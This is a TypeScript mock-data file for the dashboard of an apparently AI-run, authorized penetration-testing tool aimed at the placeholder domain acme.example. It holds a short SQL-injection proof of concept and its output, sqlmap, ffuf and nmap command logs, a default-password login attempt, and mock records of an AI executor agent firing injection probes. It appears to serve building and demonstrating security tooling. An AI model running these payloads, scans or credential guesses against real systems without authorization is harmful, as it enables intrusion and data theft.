  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── 자산 커버리지 그래프(/tasks/{id}/coverage-graph)──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "acme.example",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "acme.example",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.acme.example",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.acme.example",
      url: "https://www.acme.example",
      port: 443,
      page_title: L("Acme 首页","Acme Home","Главная Acme","Acme ホーム","Acme 홈"),
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.acme.example/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.acme.example/search?q=",
      domain: "www.acme.example",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.example",
      url: "https://api.acme.example",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.example/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.example/v1/orders?id=",
      domain: "api.acme.example",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.example",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.example",
      url: "https://admin.acme.example",
      port: 443,
      page_title: L("后台登录","Admin sign-in","Вход в админку","管理ログイン","관리자 로그인"),
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── 이 작업에서 자산과 연결된 인텐트/사실/발견 항목(/tasks/{id}/asset-refs)──
// 브로드캐스트 보드 demo: 탐색 노드 → 고정된 자산. 실제 백엔드는 exploration_anchors를 읽고, mock에서는 정적으로 몇 건을 제공한다.
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i8: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: L("对 www.acme.example 搜索接口做 SQL 注入探测","Probe SQL injection on the www.acme.example search endpoint","Проверка SQLi на поисковом эндпоинте www.acme.example","www.acme.example 検索APIへの SQLi 探査","www.acme.example 검색 엔드포인트 SQLi 탐지") },
      { id: 18, kind: "intent", state: "running", summary: L("枚举 api.acme.example 的对象越权 (IDOR)","Enumerate object-level authorization (IDOR) on api.acme.example","Перечислить объектную авторизацию (IDOR) api.acme.example","api.acme.example のオブジェクト越権（IDOR）を列挙","api.acme.example 객체 권한(IDOR) 열거") },
    ],
    facts: [{ id: 34, kind: "fact", state: "confirmed", summary: L("search?q= 参数可注入，报错回显 MySQL 语法错误","search?q= is injectable — errors reflect MySQL syntax messages","search?q= инъективен — ошибки показывают синтаксис MySQL","search?q= は注入可能。エラーに MySQL 構文エラーが反映","search?q= 인젝션 가능, 오류에 MySQL 구문 오류 반영") }],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: L("[高] SQL 注入 www.acme.example/search?q=","[High] SQL injection www.acme.example/search?q=","[Выс.] SQLi www.acme.example/search?q=","[高] SQL インジェクション www.acme.example/search?q=","[높음] SQL 인젝션 www.acme.example/search?q=") }],
  };
}

// ── 작업 공간 파일 관리자(/workspace/*, demo: 정적 예시 트리)──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content: L("# 工作区笔记\n\n（demo）这是工作空间根目录下的示例文件，可在线编辑并保存。\n","# Workspace notes\n\n(demo) A sample file in the workspace root — edit and save online.\n","# Заметки рабочей области\n\n(демо) Пример файла в корне — редактируйте и сохраняйте онлайн.\n","# ワークスペースメモ\n\n（demo）ワークスペース直下のサンプルファイル。編集・保存が可能。\n","# 작업공간 노트\n\n(demo) 작업공간 루트의 샘플 파일. 온라인 편집·저장 가능.\n"),
    },
  ],
  "t-001": [
    { name: "i13", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.example\nwww.acme.example\napi.acme.example\nadmin.acme.example\n" },
  ],
  "t-001/i13": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.example/search?q=\nimport requests\n\nr = requests.get('https://www.acme.example/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: L("<!-- (demo) 抓到的响应体片段 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) captured response fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (демо) фрагмент перехваченного ответа -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) 取得したレスポンス断片 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) 캡처한 응답 본문 조각 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n"),
    },
  ],
  transcripts: [
    { name: "exp1-worker-i13.jsonl", dir: false, size: 512, content: L("（demo）原始 LLM 对话记录示例，此处省略。","(demo) Sample raw LLM conversation record, abridged here.","(демо) Пример сырой записи LLM-диалога, сокращено.","（demo）生の LLM 対話記録のサンプル、省略。","(demo) 원본 LLM 대화 기록 예시, 생략.") },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-08-09T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── 도구 실행 이력(/commands)──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.example/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… 검색 결과 페이지 …</html>",
    is_error: false,
    created_at: T("2026-08-09T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.example/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-08-09T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "ffuf -u https://api.acme.example/FUZZ -w common.txt -mc 200,401,403" }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-08-09T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-08-09T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.acme.example/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-08-09T02:20:00Z"),
  },
];

// ── LLM 녹화(/llm/records, /llm/records/{id})──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-08-09T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "기본값",
    session_id: "exp1-worker-i13",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-08-09T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "기본값",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-08-09T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "기본값",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-08-09T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "기본값",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests(백오프 재시도함)",
  },
];

// Distinct tasks with counts, derived from llmRecords above (task picker).
const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: L("你是一个授权渗透测试系统的「执行者」…（省略）","You are the 'executor' of an authorized pentest system… (abridged)","Ты — «исполнитель» авторизованной пентест-системы… (сокращено)","あなたは許可されたペネトレ基盤の「実行者」…（省略）","당신은 승인된 침투 시스템의 '실행자'…(생략)"),
        messages: [{ role: "user", content: L("开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。","Starting the intent from the system prompt: do only this, write back only facts, stop when done.","Выполняю намерение из системного промпта: только его, только факты, стоп по завершении.","システムプロンプトのこの intent を実行開始：これのみ、事実のみ書き戻し、完了で停止。","시스템 프롬프트의 이 의도 실행 시작: 이것만, 사실만 기록, 완료 시 중지.") }],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          { type: "text", text: L("对 search?q= 做注入探测，先用报错型 payload 验证。","Probe search?q= for injection — start with an error-based payload.","Проверяем search?q= — начнём с error-based payload.","search?q= へ注入探査。まずエラーベース payload で検証。","search?q= 인젝션 탐지, 오류 기반 payload로 먼저 검증.") },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.example/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // HTTP 원문: 요청에는 정규화 뷰에서 버려지는 전체 도구 schema가 들어 있고, 응답은 원본 SSE 프레임이다.
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        { type: "text", text: L("你是一个授权渗透测试系统的「执行者」…（省略）","You are the 'executor' of an authorized pentest system… (abridged)","Ты — «исполнитель» авторизованной пентест-системы… (сокращено)","あなたは許可されたペネトレ基盤の「実行者」…（省略）","당신은 승인된 침투 시스템의 '실행자'…(생략)"), cache_control: { type: "ephemeral" } },
      ],
      messages: [{ role: "user", content: L("开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。","Starting the intent from the system prompt: do only this, write back only facts, stop when done.","Выполняю намерение из системного промпта: только его, только факты, стоп по завершении.","システムプロンプトのこの intent を実行開始：これのみ、事実のみ書き戻し、完了で停止。","시스템 프롬프트의 이 의도 실행 시작: 이것만, 사실만 기록, 완료 시 중지.") }],
      tools: [
        {
          name: "bash",
          description: "대상 환경에서 shell 명령 하나를 실행하고 출력을 반환합니다.",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"search?q=에 인젝션 탐침을 수행합니다."}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.example/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}
